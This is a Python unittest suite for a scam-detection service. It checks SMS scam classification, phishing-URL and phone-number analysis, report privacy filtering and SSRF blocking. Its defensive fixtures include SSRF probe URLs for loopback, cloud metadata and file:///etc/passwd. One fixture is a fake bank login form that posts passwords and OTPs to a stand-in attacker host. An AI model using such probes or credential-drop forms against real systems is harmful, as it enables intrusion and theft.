"""
SCAM GUARD AI - Automated Test Suite
Covers:
1. Normal benign messages.
2. Suspicious SMS messages (electricity, lottery, task scam).
3. Messages containing OTP and credential requests.
4. Messages containing urgent payment demands.
5. Genuine-looking URLs and official bank domains.
6. URLs with suspicious domain patterns (typosquatting, raw IP, high-risk TLDs).
7. Empty inputs.
8. Invalid URLs.
9. Community report submission and privacy validation.
10. API endpoint tests.
11. Phone number scam inspection.
12. Universal Omni-Scanner auto-detection.
"""

import unittest
import json
import os
import sys

# Ensure parent directory is in path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from scam_detector import SMSScamDetector
from url_checker import URLLinkChecker
from phone_checker import PhoneNumberChecker
from live_inspector import LiveWebsiteInspector, SSRFValidator, ThreatIntelligenceService, DOMForensicParser
from app import app, detect_input_type


class TestScamDetectionEngine(unittest.TestCase):

    def setUp(self):
        self.sms_detector = SMSScamDetector()
        self.url_checker = URLLinkChecker()
        self.phone_checker = PhoneNumberChecker()
        self.live_inspector = LiveWebsiteInspector()
        self.app = app.test_client()
        self.app.testing = True

    # 1. Normal Benign Messages
    def test_normal_benign_message(self):
        text = "Hey Dad, I will reach home around 7:30 PM. Please keep the dinner ready."
        res = self.sms_detector.analyze(text)
        self.assertEqual(res["risk_level"], "NO CLEAR WARNING SIGNS DETECTED")
        self.assertLess(res["risk_score"], 25)

    # 2. Suspicious SMS Messages (Electricity threat & Fake job scam)
    def test_suspicious_electricity_threat(self):
        text = "Dear consumer, electricity power will be disconnected tonight at 9:30 PM due to unpaid bill. Call officer at 9876543210 immediately."
        res = self.sms_detector.analyze(text)
        self.assertIn(res["risk_level"], ["HIGH RISK", "SUSPICIOUS"])
        self.assertGreaterEqual(res["risk_score"], 40)
        self.assertTrue(any("urgency" in cat["category_id"] for cat in res["matched_categories"]))

    def test_suspicious_telegram_task_job(self):
        text = "Work from home part-time job! Earn Rs 5,000 daily by liking YouTube videos. Join our Telegram task group now."
        res = self.sms_detector.analyze(text)
        self.assertIn(res["risk_level"], ["HIGH RISK", "SUSPICIOUS"])
        self.assertTrue(any("fake_job_offers" in cat["category_id"] for cat in res["matched_categories"]))

    # 3. Messages Containing OTP Requests (Credential Harvesting)
    def test_otp_request_message(self):
        text = "Your bank account is frozen. Please share your OTP or netbanking password immediately with verification officer to restore access."
        res = self.sms_detector.analyze(text)
        self.assertEqual(res["risk_level"], "HIGH RISK")
        self.assertGreaterEqual(res["risk_score"], 60)
        self.assertTrue(any("credential_harvesting" in cat["category_id"] for cat in res["matched_categories"]))

    # 4. Messages Containing Urgent Payment Demands / Fake Lottery
    def test_lottery_prize_message(self):
        text = "Congratulations! You have won Rs. 25,00,000 in KBC Jio lucky draw. Pay processing fee of Rs 1,500 to claim now."
        res = self.sms_detector.analyze(text)
        self.assertIn(res["risk_level"], ["HIGH RISK", "SUSPICIOUS"])
        self.assertGreaterEqual(res["risk_score"], 35)
        self.assertTrue(any("financial_lure_lottery" in cat["category_id"] for cat in res["matched_categories"]))

    # 5. Genuine-looking Official URLs
    def test_genuine_bank_url(self):
        url = "https://onlinesbi.sbi"
        res = self.url_checker.analyze(url)
        self.assertEqual(res["risk_level"], "NO CLEAR WARNING SIGNS DETECTED")
        self.assertEqual(res["risk_score"], 0)
        self.assertIn("website_profile", res)
        self.assertTrue(res["website_profile"]["is_official_verified"])

    def test_genuine_gov_url(self):
        url = "https://cybercrime.gov.in"
        res = self.url_checker.analyze(url)
        self.assertEqual(res["risk_level"], "NO CLEAR WARNING SIGNS DETECTED")
        self.assertEqual(res["risk_score"], 0)

    # 6. URLs with Suspicious Domain Patterns (Typosquatting, IP host, High-Risk TLD)
    def test_typosquatted_phishing_url(self):
        url = "https://sbi-online-kyc-verify.xyz/login"
        res = self.url_checker.analyze(url)
        self.assertEqual(res["risk_level"], "HIGH RISK")
        self.assertGreaterEqual(res["risk_score"], 60)
        self.assertTrue(any("Brand Impersonation" in f["indicator"] for f in res["findings"]))
        self.assertIn("summary_narrative", res)

    def test_raw_ip_address_url(self):
        url = "http://192.168.1.50/login"
        res = self.url_checker.analyze(url)
        self.assertEqual(res["risk_level"], "HIGH RISK")
        self.assertTrue(any("Raw IP Address" in f["indicator"] for f in res["findings"]))

    def test_high_risk_tld_url(self):
        url = "https://free-recharge-voucher.top/claim"
        res = self.url_checker.analyze(url)
        self.assertIn(res["risk_level"], ["HIGH RISK", "SUSPICIOUS"])
        self.assertTrue(any("High-Risk Phishing TLD" in f["indicator"] for f in res["findings"]))

    # 7. Empty Inputs Handling
    def test_empty_sms_input(self):
        res = self.sms_detector.analyze("")
        self.assertIn("error", res)
        self.assertEqual(res["risk_score"], 0)

        response = self.app.post("/api/analyze/sms",
                                 data=json.dumps({"message": "   "}),
                                 content_type="application/json")
        self.assertEqual(response.status_code, 400)

    def test_empty_url_input(self):
        res = self.url_checker.analyze("")
        self.assertIn("error", res)
        self.assertEqual(res["risk_score"], 0)

        response = self.app.post("/api/analyze/url",
                                 data=json.dumps({"url": ""}),
                                 content_type="application/json")
        self.assertEqual(response.status_code, 400)

    # 8. Invalid URLs Handling
    def test_invalid_url_structure(self):
        res = self.url_checker.analyze("not a url at all ://")
        self.assertIn("risk_level", res)

    # 9. Community Report Submission and Privacy Protection
    def test_community_report_submission_success(self):
        payload = {
            "category": "SMS Phishing (Smishing)",
            "title": "Automated Test Scam Report",
            "description": "Received suspicious message claiming courier address failed.",
            "suspicious_entity": "+91-99999-88888",
            "incident_date": "2026-11-22",
            "location": "Test City"
        }
        response = self.app.post("/api/reports/submit",
                                 data=json.dumps(payload),
                                 content_type="application/json")
        self.assertEqual(response.status_code, 200)
        data = json.loads(response.data)
        self.assertTrue(data["success"])
        self.assertIn("report_id", data)

    def test_community_report_privacy_filter(self):
        payload = {
            "category": "SMS Phishing (Smishing)",
            "title": "Leaked Credential Test",
            "description": "The scammer stole my account, my otp: 948218 was sent to him.",
            "suspicious_entity": "otp: 948218",
            "incident_date": "2026-11-22",
            "location": "Test City"
        }
        response = self.app.post("/api/reports/submit",
                                 data=json.dumps(payload),
                                 content_type="application/json")
        self.assertEqual(response.status_code, 400)
        data = json.loads(response.data)
        self.assertFalse(data["success"])
        self.assertIn("Privacy Protection", data["error"])

    # 10. UPI Checklist Evaluation API
    def test_upi_checklist_critical_evaluation(self):
        payload = {
            "answers": {
                "entering_pin_to_receive": True,
                "remote_access_app": True,
                "scanning_unknown_qr": False,
                "unverified_customer_care": False,
                "urgent_demands": False
            }
        }
        response = self.app.post("/api/upi/checklist",
                                 data=json.dumps(payload),
                                 content_type="application/json")
        self.assertEqual(response.status_code, 200)
        data = json.loads(response.data)
        self.assertEqual(data["evaluation"]["badge_class"], "danger")
        self.assertGreaterEqual(data["evaluation"]["risk_score"], 80)

    # 11. Phone Number Scam Inspector
    def test_phone_registered_header(self):
        res = self.phone_checker.analyze("AD-SBIIN")
        self.assertEqual(res["risk_level"], "NO CLEAR WARNING SIGNS DETECTED")
        self.assertEqual(res["badge_class"], "success")

    def test_phone_personal_mobile_warning(self):
        res = self.phone_checker.analyze("+91-98765-43210")
        self.assertIn(res["risk_level"], ["HIGH RISK", "SUSPICIOUS"])
        self.assertTrue(any("Personal 10-Digit Mobile Number" in f["indicator"] for f in res["findings"]))

    def test_phone_international_wangiri(self):
        res = self.phone_checker.analyze("+92-300-1234567")
        self.assertEqual(res["risk_level"], "HIGH RISK")
        self.assertEqual(res["origin"], "Pakistan")

    # 12. Universal Omni-Scanner Auto-Detection & Endpoint
    def test_detect_input_type_logic(self):
        self.assertEqual(detect_input_type("https://sbi-kyc.xyz/login"), "url")
        self.assertEqual(detect_input_type("onlinesbi.sbi"), "url")
        self.assertEqual(detect_input_type("192.168.1.1/login"), "url")
        self.assertEqual(detect_input_type("+91-9876543210"), "phone")
        self.assertEqual(detect_input_type("AD-SBIIN"), "phone")
        self.assertEqual(detect_input_type("Dear user your power will be cut tonight"), "sms")

    def test_universal_api_endpoint(self):
        # Scan URL
        res_url = self.app.post("/api/analyze/universal",
                                data=json.dumps({"input": "https://sbi-online-kyc-verify.xyz"}),
                                content_type="application/json")
        self.assertEqual(res_url.status_code, 200)
        data_url = json.loads(res_url.data)
        self.assertEqual(data_url["detected_type"], "url")
        self.assertEqual(data_url["result"]["risk_level"], "HIGH RISK")

        # Scan Phone
        res_phone = self.app.post("/api/analyze/universal",
                                  data=json.dumps({"input": "+91-98765-43210"}),
                                  content_type="application/json")
        self.assertEqual(res_phone.status_code, 200)
        data_phone = json.loads(res_phone.data)
        self.assertEqual(data_phone["detected_type"], "phone")

        # Scan SMS
        res_sms = self.app.post("/api/analyze/universal",
                                data=json.dumps({"input": "Dear customer your electricity power will be disconnected tonight at 9:30 PM"}),
                                content_type="application/json")
        self.assertEqual(res_sms.status_code, 200)
        data_sms = json.loads(res_sms.data)
        self.assertEqual(data_sms["detected_type"], "sms")

    # 13. Safe Live Website Inspection & Sandboxed Worker Tests
    def test_ssrf_validator_blocks_private_destinations(self):
        # Loopback
        safe, reason, _, _ = SSRFValidator.is_safe_url("http://127.0.0.1:5000")
        self.assertFalse(safe)
        self.assertIn("private network", reason.lower())

        # Link-local / Cloud Metadata
        safe, reason, _, _ = SSRFValidator.is_safe_url("https://169.254.169.254/latest/meta-data")
        self.assertFalse(safe)
        self.assertTrue(any(k in reason.lower() for k in ["link-local", "metadata", "prohibited", "internal"]))

        # Private RFC 1918
        safe, reason, _, _ = SSRFValidator.is_safe_url("http://192.168.1.1/admin")
        self.assertFalse(safe)
        self.assertIn("private network", reason.lower())

    def test_ssrf_validator_blocks_internal_hostnames(self):
        safe, reason, _, _ = SSRFValidator.is_safe_url("http://localhost:8080")
        self.assertFalse(safe)
        self.assertIn("prohibited internal", reason.lower())

        safe, reason, _, _ = SSRFValidator.is_safe_url("http://server.internal/api")
        self.assertFalse(safe)
        self.assertIn("prohibited internal", reason.lower())

    def test_ssrf_validator_strictly_requires_http_https(self):
        for bad_url in ["file:///etc/passwd", "javascript:alert(1)", "ftp://files.com", "data:text/html,test"]:
            safe, reason, _, _ = SSRFValidator.is_safe_url(bad_url)
            self.assertFalse(safe)
            self.assertIn("only http and https", reason.lower())

    def test_threat_intelligence_service(self):
        # Known threat
        ti_mal = ThreatIntelligenceService.check_reputation("sbi-online-kyc-verify.xyz")
        self.assertEqual(ti_mal["reputation_verdict"], "MALICIOUS")
        self.assertGreaterEqual(ti_mal["threat_intel_score"], 90)

        # Official verified domain
        ti_off = ThreatIntelligenceService.check_reputation("onlinesbi.sbi")
        self.assertEqual(ti_off["reputation_verdict"], "BENIGN / VERIFIED")
        self.assertTrue(ti_off["is_official"])
        self.assertEqual(ti_off["threat_intel_score"], 0)

    def test_dom_forensics_parser_detects_credentials_and_brand(self):
        html = """
        <html>
        <head><title>HDFC Bank Netbanking Login</title></head>
        <body>
          <form action="http://evil-attacker.xyz/drop.php" method="POST">
            <input type="text" name="customer_id">
            <input type="password" name="password">
            <input type="text" name="otp_token">
          </form>
        </body>
        </html>
        """
        parser = DOMForensicParser("https://fake-hdfc-portal.xyz/login")
        parser.feed(html)
        self.assertEqual(len(parser.forms), 1)
        form = parser.forms[0]
        self.assertTrue(form["has_password"])
        self.assertTrue(form["has_otp"])
        self.assertTrue(form["is_external"])
        self.assertEqual(form["action_domain"], "evil-attacker.xyz")

    def test_live_inspector_controlled_demo_phishing(self):
        report = self.live_inspector.run_controlled_demo("phishing_sbi")
        self.assertTrue(report["success"])
        self.assertEqual(report["risk_level"], "HIGH RISK")
        self.assertGreaterEqual(report["risk_score"], 80)
        self.assertEqual(report["dom_metrics"]["password_forms"], 1)
        self.assertEqual(report["dom_metrics"]["external_forms"], 1)
        self.assertTrue(any("Brand Impersonation" in f["category"] for f in report["findings"]))

    def test_live_inspector_controlled_demo_official(self):
        report = self.live_inspector.run_controlled_demo("official_portal")
        self.assertTrue(report["success"])
        self.assertEqual(report["risk_level"], "LOW RISK")
        self.assertLessEqual(report["risk_score"], 25)

    def test_live_inspector_unreachable_domain_returns_unknown(self):
        # Requirement 9 & 12: clearly report that website could not be verified with UNKNOWN
        report = self.live_inspector.inspect("https://this-domain-does-not-exist-test-xyz-998877.xyz")
        self.assertTrue(report["success"])
        self.assertEqual(report["risk_level"], "UNKNOWN")
        self.assertIn("COULD NOT BE VERIFIED", report["summary_statement"])

    def test_live_inspector_api_endpoints(self):
        # Demo endpoint
        res = self.app.post("/api/inspect/demo",
                            data=json.dumps({"scenario": "phishing_sbi"}),
                            content_type="application/json")
        self.assertEqual(res.status_code, 200)
        data = json.loads(res.data)
        self.assertTrue(data["success"])
        self.assertEqual(data["report"]["risk_level"], "HIGH RISK")

        # Live inspection endpoint with SSRF block
        res_ssrf = self.app.post("/api/inspect/live",
                                 data=json.dumps({"url": "http://127.0.0.1:5000"}),
                                 content_type="application/json")
        self.assertEqual(res_ssrf.status_code, 200)
        data_ssrf = json.loads(res_ssrf.data)
        self.assertEqual(data_ssrf["report"]["risk_level"], "HIGH RISK")
        self.assertIn("SSRF", data_ssrf["report"]["findings"][0]["category"])


if __name__ == "__main__":
    unittest.main()
